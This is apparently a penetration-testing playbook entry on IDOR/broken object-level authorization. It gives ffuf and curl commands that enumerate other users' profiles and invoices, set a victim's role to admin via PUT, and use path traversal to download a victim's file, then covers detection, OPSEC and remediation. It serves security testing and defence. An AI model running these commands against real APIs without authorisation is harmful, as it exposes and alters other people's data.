---
id: WEB-IDOR
title: "IDOR / Broken Object-Level Authorization"
category: web-application
attack: ["T1190"]
platforms: ["web"]
tags: ["idor", "bola", "authorization", "api"]
tools: ["burpsuite", "ffuf", "autorize"]
risk: low
---
# IDOR / Broken Object-Level Authorization

> **ATT&CK:** T1190 · **Category:** Web Application (VAPT) · **Platforms:** web · **OPSEC risk:** low

## Overview

Insecure Direct Object Reference (a.k.a. Broken Object-Level Authorization, OWASP API #1) occurs when an endpoint exposes a reference to an object - an integer ID, filename, UUID, or GUID - and authorizes only that the caller is logged in, not that they own the object. An attacker swaps the identifier to read or modify other users' data. It is among the most common and highest-impact API findings and requires no exploit payload, only identifier manipulation.

## Commands

```bash
# Enumerate sequential object IDs with a low-privilege token; 200s reveal unauthorized reads.
ffuf -u "https://<TARGET>/api/users/FUZZ/profile" -w <(seq 1 5000) -H "Authorization: Bearer <TOKEN>" -mc 200
# Filter out proper denials to isolate records that leak across tenants.
ffuf -u "https://<TARGET>/api/invoices/FUZZ" -w ids.txt -H "Cookie: session=<USER_A_SESSION>" -fr "Forbidden"
# Test write-side IDOR / mass assignment against another user's object.
curl -X PUT "https://<TARGET>/api/users/<VICTIM_ID>" -H "Authorization: Bearer <ATTACKER_TOKEN>" -H 'Content-Type: application/json' --data-binary '{"role":"admin"}'
# Autorize replays each request with the low-priv session and flags endpoints missing an object-level check.
# Burp Autorize: configure low-priv cookie, browse as high-priv user
# Path/reference manipulation variant against a file-serving endpoint.
curl "https://<TARGET>/download?file=../../users/<VICTIM>/report.pdf" -H "Authorization: Bearer <TOKEN>"
```

## Detection & OPSEC

IDOR is among the quietest web attacks - requests are fully authenticated and syntactically valid, so WAFs and signature IDS see nothing anomalous. The telltale is behavioral: one account accessing a large range of sequential object IDs, a spike in 403/404 responses, or a single session touching many distinct tenants/users. API gateways and anomaly-detection layers (rate-per-object, per-user access graphs) can surface this; raw access logs usually won't without per-object authorization logging. Automated enumeration (ffuf) does create a request-volume spike that stands out if the API is normally low-traffic.

## Remediation

Enforce object-level authorization on the server for every request - verify the authenticated principal owns or is granted access to the specific object, using a centralized, deny-by-default policy rather than ad-hoc per-endpoint checks. Treat unpredictable identifiers (random UUIDs) as defense-in-depth only, never as the control. Reject mass-assignment of privileged fields by binding to explicit DTOs/allowlists. Log and alert on authorization failures and on sessions accessing abnormal numbers of distinct objects.

## References

- https://owasp.org/API-Security/editions/2023/en/0xa1-broken-object-level-authorization/
- https://portswigger.net/web-security/access-control/idor
- https://cheatsheetseries.owasp.org/cheatsheets/Insecure_Direct_Object_Reference_Prevention_Cheat_Sheet.html

